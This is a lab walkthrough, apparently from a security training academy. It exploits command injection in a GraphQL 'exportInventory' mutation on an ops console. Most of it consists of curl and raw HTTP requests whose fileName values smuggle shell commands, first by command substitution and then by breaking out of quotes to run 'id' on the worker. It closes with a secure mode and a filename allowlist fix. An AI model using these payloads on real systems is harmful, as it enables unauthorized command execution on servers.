# Walkthrough — Ops console GraphQL: an export mutation and its file

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` ·
**Worker:** `export-gql-01` (Alpine, `/bin/sh` = BusyBox ash)

## 1. Find the mutation

1. Copy your API key from **Developers** and list the mutations and the export queries:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' -d "$1" "$NX/graphql"; echo; }
   gql '{"query": "{ __schema { mutationType { fields { name description args { name } } } } }"}'
   ```

   `exportInventory(site, fileName)` "Export a site's server inventory as CSV into the export folder".
   The query type has `exportedFiles` and `exportedFile(name)` to read that folder.

## 2. Use it normally

2. A mutation is sent like a query, with the `mutation` keyword. Variables keep the quoting simple:

   ```bash
   gql '{"query": "mutation($s: String!, $f: String!) { exportInventory(site: $s, fileName: $f) { fileName rows size } }",
         "variables": {"s": "FRA1", "f": "fra1-today.csv"}}'
   gql '{"query": "{ exportedFiles { name size } }"}'
   gql '{"query": "{ exportedFile(name: \"fra1-today.csv\") { content } }"}'
   ```

   The file is the site's servers as CSV. A name that does not end in `.csv` is refused:
   `fileName must end in .csv.` — the only rule on it.

## 3. Test the file name

3. The export is written by a shell redirection into `"exports/<fileName>"`. A command substitution inside the
   double quotes runs first:

   ```bash
   gql '{"query": "mutation($f: String!) { exportInventory(site: \"FRA1\", fileName: $f) { fileName } }",
         "variables": {"f": "x$(echo nexaops-$((6*7)) > exports/check.csv).csv"}}'
   gql '{"query": "{ exportedFile(name: \"check.csv\") { content } }"}'
   ```

   `check.csv` contains `nexaops-42`.

## 4. Execute the objective

4. Close the quote, run `id` and redirect it into a new file of the export folder. The name still ends in `.csv`
   because the closing quote of the command line comes from the node itself:

   ```bash
   gql '{"query": "mutation($f: String!) { exportInventory(site: \"FRA1\", fileName: $f) { fileName } }",
         "variables": {"f": "fra1.csv\"; id > \"exports/proof.csv"}}'
   gql '{"query": "{ exportedFile(name: \"proof.csv\") { content } }"}'
   ```

   The node ran `(head …; grep ",FRA1," data/inventory.csv) > "exports/fra1.csv"; id > "exports/proof.csv"`,
   and `content` is `uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)`.

The two requests as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query": "mutation($f: String!) { exportInventory(site: \"FRA1\", fileName: $f) { fileName } }", "variables": {"f": "fra1.csv\"; id > \"exports/proof.csv"}}
```

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query": "{ exportedFile(name: \"proof.csv\") { content } }"}
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `exportedFile` returns a file holding `id` output **and** the audit shows `id` ran inside an
`inventory.export` operation in vulnerable mode. A file you only typed `uid=…` into does not count.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `exportInventory(site: "FRA1", fileName: "fra1-today.csv")` still works.
3. The payload now answers `"exportInventory": null` with
   `fileName may only contain letters, digits, dots, dashes and underscores, and end in .csv.`, and
   `exportedFile(name: "proof.csv")` answers `Export file not found.`

## Why the fix works

```python
if not NAME_RE.fullmatch(name):                 # [A-Za-z0-9][A-Za-z0-9._-]{0,80}\.csv
    raise UserError(NAME_RULE)
with os.fdopen(fd, "w") as fh: fh.write(...)    # the file is written by Python, not by a shell redirection
```

A mutation argument is user input like any other. Whatever the GraphQL type, the content has to be checked in
full, and file names must never be built into a command line.
